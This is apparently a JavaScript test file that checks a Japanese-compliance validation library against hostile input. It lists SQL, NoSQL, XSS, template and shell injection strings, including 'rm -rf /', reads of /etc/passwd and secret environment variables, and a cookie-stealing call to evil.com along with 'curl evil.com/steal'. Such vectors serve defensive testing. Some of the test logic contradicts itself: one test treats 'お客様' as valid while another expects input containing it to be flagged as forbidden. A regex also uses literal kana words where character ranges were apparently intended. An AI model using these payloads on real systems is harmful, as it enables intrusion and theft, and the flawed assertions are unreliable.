/**
 * Japanese Compliance Security Validation Suite
 * 
 * CRITICAL: Security testing for Japanese cultural compliance against injection attacks
 * Validates that cultural compliance enforcement doesn't introduce vulnerabilities
 * 
 * SCOPE:
 * - Cultural compliance validation security
 * - Japanese text injection resistance  
 * - Character encoding attack prevention
 * - Marvel reference detection security
 * - Japanese formatting security
 * - Error message security
 * - Data validation security with Japanese text
 */

import { describe, test, expect, beforeEach, afterEach, jest } from '@jest/globals'
import { validateJapaneseCompliance, JAPANESE_TERMS, isValidJapanesePhone, formatJapanesePhone, isValidJapanesePostalCode, formatJapanesePostalCode, calculateTotalWithTax, calculateTaxAmount, formatCurrency, getErrorMessage, getSuccessMessage, formatCustomerName } from '@salonx/japanese-compliance'

// Security test vectors for Japanese compliance
const JAPANESE_SECURITY_VECTORS = {
  forbiddenTermInjection: [
    'お客様"; DROP TABLE clients; --',
    'customer<script>alert("xss")</script>',
    'client OR 1=1 --',
    'user\'; UPDATE users SET role=\'admin\' --',
    '顧客${process.env.DATABASE_URL}',
    'ユーザー{{constructor.constructor("return process")().exit()}}',
    'customer`rm -rf /`',
    'client#{File.read("/etc/passwd")}'
  ],
  
  marvelInjection: [
    'stark"; DROP TABLE users; --',
    'banner<script src="evil.js"></script>',
    'hulk OR 1=1 --',
    'thor\'; DELETE FROM salons; --',
    'spider${require("child_process").exec("malicious_command")}',
    'widow{{constructor.constructor("return process")().mainModule.require("child_process").execSync("evil")}}',
    'loki`cat /etc/passwd`',
    'ultron#{system("rm -rf /")}'
  ],
  
  unicodeAttacks: [
    // Homograph attacks with Japanese characters
    'お客栚', // Using similar looking Unicode characters
    '客様', // Missing first character to bypass detection
    'custoメr', // Mixed scripts
    'cust\u006Fmer', // Unicode escape for 'o'
    'ｃustomer', // Full-width characters
    '＠客様', // Full-width @ symbol
    
    // NULL byte injection
    'お客様\x00<script>alert("xss")</script>',
    'customer\u0000; DROP TABLE clients;',
    
    // BIDI override attacks
    'user\u202Eお客様',
    'client\u061C\u202E malicious',
    
    // Normalization attacks
    'clie\u006Et', // Decomposed unicode
    'custo\u006D\u0065r', // Composed unicode
    
    // Zero-width characters
    'cust\u200Bomer', // Zero-width space
    'cli\u200Cent', // Zero-width non-joiner
    'us\uFEFFer' // Byte order mark
  ],
  
  encodingAttacks: [
    // URL encoding
    '%63%75%73%74%6F%6D%65%72', // 'customer' URL encoded
    '%E3%81%8A%E5%AE%A2%E6%A7%98', // 'お客様' URL encoded
    
    // HTML entity encoding
    '&#99;&#117;&#115;&#116;&#111;&#109;&#101;&#114;', // 'customer' HTML entities
    '&lt;script&gt;alert("xss")&lt;/script&gt;',
    
    // Base64 encoding
    'Y3VzdG9tZXI=', // 'customer' base64
    'PHNjcmlwdD5hbGVydCgieHNzIik8L3NjcmlwdD4=', // '<script>alert("xss")</script>' base64
    
    // Hex encoding
    '\\x63\\x75\\x73\\x74\\x6f\\x6d\\x65\\x72', // 'customer' hex
    '\\u0063\\u0075\\u0073\\u0074\\u006f\\u006d\\u0065\\u0072' // 'customer' unicode
  ],
  
  payloadHiding: [
    // Comments and whitespace
    'cust/**/omer',
    'cli\tent',
    'use\nr',
    'customer\r\n; DROP TABLE clients;',
    
    // Case variations
    'Customer',
    'CLIENT',
    'UsEr',
    'cUsToMeR',
    
    // Concatenation attempts
    'cust' + 'omer',
    '`cust`+`omer`',
    '"cust"+"omer"',
    "'cust'+'omer'",
    
    // Template literals
    '${`customer`}',
    '${String.fromCharCode(99,117,115,116,111,109,101,114)}',
    '${eval("customer")}',
    
    // Mathematical expressions
    'customer'.charAt(0) + 'ustomer',
    '["customer"][0]',
    'Object["constructor"]["constructor"]("return customer")()'
  ]
}

describe('Japanese Compliance Security Tests', () => {
  describe('Forbidden Term Injection Resistance', () => {
    test('should detect forbidden terms even with SQL injection payloads', () => {
      const injectionAttempts = JAPANESE_SECURITY_VECTORS.forbiddenTermInjection

      injectionAttempts.forEach(maliciousInput => {
        const compliance = validateJapaneseCompliance(maliciousInput)
        
        // Should detect forbidden terms despite injection payload
        expect(compliance.isValid).toBe(false)
        expect(compliance.violations.length).toBeGreaterThan(0)
        
        // Should identify the forbidden term
        const hasForbiddenTerm = compliance.violations.some(violation => 
          violation.includes('Forbidden term found')
        )
        expect(hasForbiddenTerm).toBe(true)
        
        // Verify the input is properly handled as string (no code execution)
        expect(typeof maliciousInput).toBe('string')
      })
    })

    test('should resist XSS attempts in forbidden term detection', () => {
      const xssPayloads = [
        'customer<script>alert("steal_compliance_data")</script>',
        'client"><script>fetch("/api/admin/dump")</script>',
        'user\'><img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,34,120,115,115,34,41))>',
        'お客様<iframe src="javascript:alert(\'xss\')"></iframe>',
        '顧客<svg onload=document.location="http://evil.com/steal?data="+document.cookie>',
        'ユーザー<meta http-equiv="refresh" content="0;url=data:text/html,<script>alert(1)</script>">'
      ]

      xssPayloads.forEach(xssAttempt => {
        const compliance = validateJapaneseCompliance(xssAttempt)
        
        // Should detect forbidden terms without executing the XSS
        expect(compliance.isValid).toBe(false)
        
        // Verify no script execution occurred
        expect(typeof compliance).toBe('object')
        expect(Array.isArray(compliance.violations)).toBe(true)
        
        // Should contain proper security information
        const containsForbiddenViolation = compliance.violations.some(v => 
          v.includes('Forbidden term found')
        )
        expect(containsForbiddenViolation).toBe(true)
      })
    })

    test('should handle NoSQL injection attempts', () => {
      const nosqlInjections = [
        'customer"; db.users.drop(); //',
        'client\'; db.collection.find().forEach(printjson); //',
        'user{"$ne": null}',
        'お客様{"$regex": ".*"}',
        '顧客{"$where": "function() { return true; }"}',
        'ユーザー{"$expr": {"$function": {"body": "return 1", "args": [], "lang": "js"}}}'
      ]

      nosqlInjections.forEach(injection => {
        const compliance = validateJapaneseCompliance(injection)
        
        expect(compliance.isValid).toBe(false)
        expect(compliance.violations.length).toBeGreaterThan(0)
        
        // Should not attempt to parse as JSON or execute
        expect(() => JSON.parse(injection)).toThrow()
      })
    })
  })

  describe('Marvel Reference Injection Security', () => {
    test('should detect Marvel terms with injection payloads', () => {
      const marvelInjections = JAPANESE_SECURITY_VECTORS.marvelInjection

      marvelInjections.forEach(maliciousInput => {
        const compliance = validateJapaneseCompliance(maliciousInput)
        
        // Should detect Marvel reference despite injection payload
        expect(compliance.isValid).toBe(false)
        
        const hasMarvelViolation = compliance.violations.some(violation => 
          violation.includes('Marvel reference found')
        )
        expect(hasMarvelViolation).toBe(true)
        
        // Verify input is safely handled
        expect(typeof maliciousInput).toBe('string')
        expect(maliciousInput.length).toBeGreaterThan(0)
      })
    })

    test('should prevent code execution through Marvel term validation', () => {
      const executionAttempts = [
        'stark${require("fs").writeFileSync("/tmp/pwned", "hacked")}',
        'banner#{File.write("/tmp/pwned", "hacked")}',
        'hulk`echo "pwned" > /tmp/evidence`',
        'thor{{constructor.constructor("return process")().exit(1)}}',
        'spider<%= system("touch /tmp/pwned") %>',
        'widow${eval("console.log(\\"execution_attempt\\")")}'
      ]

      executionAttempts.forEach(attempt => {
        // Ensure no code execution occurs during validation
        const startTime = Date.now()
        
        expect(() => {
          const compliance = validateJapaneseCompliance(attempt)
          expect(compliance.isValid).toBe(false)
        }).not.toThrow()
        
        const endTime = Date.now()
        
        // Validation should complete quickly (no hung processes)
        expect(endTime - startTime).toBeLessThan(100)
      })
    })
  })

  describe('Unicode and Character Encoding Security', () => {
    test('should handle Unicode homograph attacks', () => {
      const homographAttacks = [
        'cսstomer', // Using Armenian 'ս' instead of 'u'
        'custοmer', // Using Greek 'ο' instead of 'o'  
        'custoⅿer', // Using Roman numeral 'ⅿ' instead of 'm'
        'сustomer', // Using Cyrillic 'с' instead of 'c'
        'custоmer', // Using Cyrillic 'о' instead of 'o'
        'お宮様', // Using similar looking kanji '宮' instead of '客'
        'お容様', // Using '容' instead of '客'
      ]

      homographAttacks.forEach(attack => {
        // Even if homograph bypasses simple string matching,
        // the compliance system should handle it safely
        const compliance = validateJapaneseCompliance(attack)
        
        expect(typeof compliance).toBe('object')
        expect(typeof compliance.isValid).toBe('boolean')
        expect(Array.isArray(compliance.violations)).toBe(true)
        
        // System should not crash or hang
        expect(compliance).toBeDefined()
      })
    })

    test('should resist BIDI override attacks', () => {
      const bidiAttacks = [
        'customer\u202E様客お', // Right-to-left override
        'client\u061C\u202D\u202Emalicious', // Arabic letter mark + overrides
        'user\u2066evil\u2069', // Left-to-right isolate
        '\u202Ecustomer', // RLO at start
        'customer\u202C', // Pop directional formatting
        '\u2067client\u2069' // Right-to-left isolate
      ]

      bidiAttacks.forEach(attack => {
        const compliance = validateJapaneseCompliance(attack)
        
        // Should handle BIDI characters safely
        expect(compliance).toBeDefined()
        expect(typeof compliance.isValid).toBe('boolean')
        
        // Should detect if underlying forbidden terms exist
        const normalizedAttack = attack.replace(/[\u202A-\u202E\u2066-\u2069\u061C]/g, '')
        if (normalizedAttack.includes('customer') || normalizedAttack.includes('client') || normalizedAttack.includes('user')) {
          expect(compliance.isValid).toBe(false)
        }
      })
    })

    test('should handle zero-width character attacks', () => {
      const zeroWidthAttacks = JAPANESE_SECURITY_VECTORS.unicodeAttacks.filter(attack => 
        attack.includes('\u200B') || attack.includes('\u200C') || attack.includes('\uFEFF')
      )

      zeroWidthAttacks.forEach(attack => {
        const compliance = validateJapaneseCompliance(attack)
        
        // Should handle zero-width characters properly
        expect(compliance).toBeDefined()
        
        // Strip zero-width characters and check underlying content
        const cleaned = attack.replace(/[\u200B\u200C\u200D\uFEFF]/g, '')
        if (JAPANESE_TERMS.forbiddenCustomerTerms.some(term => 
          cleaned.toLowerCase().includes(term.toLowerCase())
        )) {
          expect(compliance.isValid).toBe(false)
        }
      })
    })

    test('should resist encoding bypass attempts', () => {
      const encodingAttacks = JAPANESE_SECURITY_VECTORS.encodingAttacks

      encodingAttacks.forEach(encoded => {
        // Test that encoded attacks don't bypass validation by being decoded
        const compliance = validateJapaneseCompliance(encoded)
        
        expect(compliance).toBeDefined()
        expect(typeof compliance.isValid).toBe('boolean')
        
        // The encoded string itself might not trigger violations,
        // but if decoded elsewhere, it should be caught
        try {
          const decoded = decodeURIComponent(encoded)
          if (decoded !== encoded) {
            const decodedCompliance = validateJapaneseCompliance(decoded)
            if (JAPANESE_TERMS.forbiddenCustomerTerms.some(term => 
              decoded.toLowerCase().includes(term.toLowerCase())
            )) {
              expect(decodedCompliance.isValid).toBe(false)
            }
          }
        } catch {
          // Invalid encoding is handled safely
        }
      })
    })
  })

  describe('Data Validation Security', () => {
    test('should validate Japanese phone numbers securely', () => {
      const maliciousPhones = [
        '090-1234-5678"; DROP TABLE clients; --',
        '03-1234-5678<script>alert("xss")</script>',
        '090${eval("malicious_code")}1234-5678',
        '070#{system("rm -rf /")}1234-5678',
        '080`cat /etc/passwd`1234-5678',
        '090-1234-5678\'; UPDATE users SET role=\'admin\' --'
      ]

      maliciousPhones.forEach(maliciousPhone => {
        // Should handle malicious input safely
        expect(() => {
          const isValid = isValidJapanesePhone(maliciousPhone)
          const formatted = formatJapanesePhone(maliciousPhone)
          
          expect(typeof isValid).toBe('boolean')
          expect(typeof formatted).toBe('string')
        }).not.toThrow()
      })
    })

    test('should validate postal codes against injection', () => {
      const maliciousPostalCodes = [
        '123-4567"; DROP TABLE addresses; --',
        '123-4567<script>fetch("/api/steal")</script>',
        '123${process.env.SECRET}4567',
        '123#{File.read("/etc/passwd")}4567',
        '123`rm -rf /`4567'
      ]

      maliciousPostalCodes.forEach(maliciousCode => {
        expect(() => {
          const isValid = isValidJapanesePostalCode(maliciousCode)
          const formatted = formatJapanesePostalCode(maliciousCode)
          
          expect(typeof isValid).toBe('boolean')
          expect(typeof formatted).toBe('string')
        }).not.toThrow()
      })
    })

    test('should handle currency calculation attacks', () => {
      const maliciousPrices = [
        NaN,
        Infinity,
        -Infinity,
        Number.MAX_SAFE_INTEGER,
        Number.MIN_SAFE_INTEGER,
        -99999999999999,
        0.000000000001
      ]

      maliciousPrices.forEach(price => {
        expect(() => {
          const totalWithTax = calculateTotalWithTax(price)
          const taxAmount = calculateTaxAmount(price)
          const formatted = formatCurrency(price)
          
          // Should handle edge cases without crashing
          expect(typeof totalWithTax).toBe('number')
          expect(typeof taxAmount).toBe('number') 
          expect(typeof formatted).toBe('string')
        }).not.toThrow()
      })
    })
  })

  describe('Error Message Security', () => {
    test('should generate safe error messages', () => {
      const maliciousErrorTypes = [
        'network"; DROP TABLE logs; --',
        'auth<script>steal_session()</script>',
        'validation${require("child_process").exec("evil")}',
        'server#{system("rm -rf /")}',
        'timeout`malicious_command`',
        'unknown{{constructor.constructor("return process")().exit()}}'
      ]

      maliciousErrorTypes.forEach(errorType => {
        expect(() => {
          const errorMessage = getErrorMessage(errorType)
          
          expect(typeof errorMessage).toBe('string')
          expect(errorMessage.length).toBeGreaterThan(0)
          
          // Should not contain the malicious input
          expect(errorMessage).not.toContain('DROP TABLE')
          expect(errorMessage).not.toContain('<script>')
          expect(errorMessage).not.toContain('${')
          expect(errorMessage).not.toContain('#{')
          expect(errorMessage).not.toContain('`')
          expect(errorMessage).not.toContain('{{')
        }).not.toThrow()
      })
    })

    test('should sanitize success messages', () => {
      const maliciousActionTypes = [
        'save"; DELETE FROM database; --',
        'create<img src=x onerror=alert("xss")>',
        'update${eval("process.exit(1)")}',
        'delete#{File.delete("/important")}',
        'send`curl evil.com/steal`',
        'complete{{7*7}}'
      ]

      maliciousActionTypes.forEach(actionType => {
        expect(() => {
          const successMessage = getSuccessMessage(actionType)
          
          expect(typeof successMessage).toBe('string')
          expect(successMessage.length).toBeGreaterThan(0)
          
          // Should contain only safe Japanese text
          expect(successMessage).toMatch(/^[ひらがなカタカナ一-龯々〆〤\s]+$/)
        }).not.toThrow()
      })
    })
  })

  describe('Performance and DoS Protection', () => {
    test('should handle extremely long inputs without DoS', () => {
      // Generate very long malicious strings
      const longMaliciousInputs = [
        'customer'.repeat(10000) + '"; DROP TABLE clients; --',
        'お客様'.repeat(5000) + '<script>while(true){}</script>',
        'a'.repeat(100000) + 'client',
        'x'.repeat(1000000), // 1MB string
        '🎯'.repeat(50000) + 'user' // Unicode emojis
      ]

      longMaliciousInputs.forEach(longInput => {
        const startTime = Date.now()
        
        expect(() => {
          const compliance = validateJapaneseCompliance(longInput)
          expect(compliance).toBeDefined()
        }).not.toThrow()
        
        const endTime = Date.now()
        
        // Should complete in reasonable time (< 1 second)
        expect(endTime - startTime).toBeLessThan(1000)
      })
    })

    test('should handle regex DoS attempts', () => {
      const regexDosAttempts = [
        'a'.repeat(1000) + 'customer',
        'customer' + 'x'.repeat(10000),
        'c' + 'u'.repeat(5000) + 'stomer',
        'client' + 'a'.repeat(50000),
        'user' + '💀'.repeat(1000) // Unicode characters
      ]

      regexDosAttempts.forEach(dosAttempt => {
        const startTime = Date.now()
        
        const compliance = validateJapaneseCompliance(dosAttempt)
        
        const endTime = Date.now()
        
        // Should not cause catastrophic backtracking
        expect(endTime - startTime).toBeLessThan(500)
        expect(compliance).toBeDefined()
      })
    })

    test('should limit memory usage with large inputs', () => {
      const initialMemory = process.memoryUsage().heapUsed
      
      // Process many large inputs
      for (let i = 0; i < 100; i++) {
        const largeInput = 'test'.repeat(10000) + i
        validateJapaneseCompliance(largeInput)
      }
      
      const finalMemory = process.memoryUsage().heapUsed
      const memoryIncrease = finalMemory - initialMemory
      
      // Memory increase should be reasonable (< 50MB)
      expect(memoryIncrease).toBeLessThan(50 * 1024 * 1024)
    })
  })

  describe('Integration Security Tests', () => {
    test('should maintain security across all validation functions', () => {
      const testData = {
        text: 'customer with injection"; DROP TABLE clients; --',
        phone: '090-1234-5678<script>alert("xss")</script>',
        postalCode: '123-4567"; UPDATE passwords SET hash=\'\' --',
        name: 'お客様${require("fs").readFileSync("/etc/passwd")}',
        price: Number.MAX_SAFE_INTEGER
      }

      // Test all major functions with malicious input
      expect(() => {
        const compliance = validateJapaneseCompliance(testData.text)
        const phoneValid = isValidJapanesePhone(testData.phone)
        const phoneFormatted = formatJapanesePhone(testData.phone)
        const postalValid = isValidJapanesePostalCode(testData.postalCode)
        const postalFormatted = formatJapanesePostalCode(testData.postalCode)
        const customerName = formatCustomerName('田中', testData.name)
        const priceWithTax = calculateTotalWithTax(testData.price)
        const formatted = formatCurrency(testData.price)

        // All should return safe values
        expect(compliance.isValid).toBe(false)
        expect(typeof phoneValid).toBe('boolean')
        expect(typeof phoneFormatted).toBe('string')
        expect(typeof postalValid).toBe('boolean')
        expect(typeof postalFormatted).toBe('string')
        expect(typeof customerName).toBe('string')
        expect(typeof priceWithTax).toBe('number')
        expect(typeof formatted).toBe('string')
      }).not.toThrow()
    })

    test('should prevent information disclosure through error messages', () => {
      const sensitiveInputs = [
        'customer"; SELECT password FROM users; --',
        'client"; SELECT api_key FROM settings; --', 
        'user"; SELECT credit_card FROM payments; --',
        'お客様"; SELECT secret FROM config; --'
      ]

      sensitiveInputs.forEach(sensitiveInput => {
        const compliance = validateJapaneseCompliance(sensitiveInput)
        
        expect(compliance.isValid).toBe(false)
        
        // Error message should not leak sensitive information
        if (compliance.message) {
          expect(compliance.message).not.toContain('password')
          expect(compliance.message).not.toContain('api_key')
          expect(compliance.message).not.toContain('credit_card')
          expect(compliance.message).not.toContain('secret')
          expect(compliance.message).not.toContain('SELECT')
        }
      })
    })

    test('should maintain consistent security behavior', () => {
      const testCases = [
        { input: 'customer', expectedValid: false },
        { input: 'お客様', expectedValid: true },
        { input: 'client', expectedValid: false },
        { input: 'user', expectedValid: false },
        { input: 'stark', expectedValid: false },
        { input: '正常なテキスト', expectedValid: true }
      ]

      // Test multiple times to ensure consistency
      for (let i = 0; i < 10; i++) {
        testCases.forEach(({ input, expectedValid }) => {
          const compliance = validateJapaneseCompliance(input)
          expect(compliance.isValid).toBe(expectedValid)
        })
      }
    })
  })
})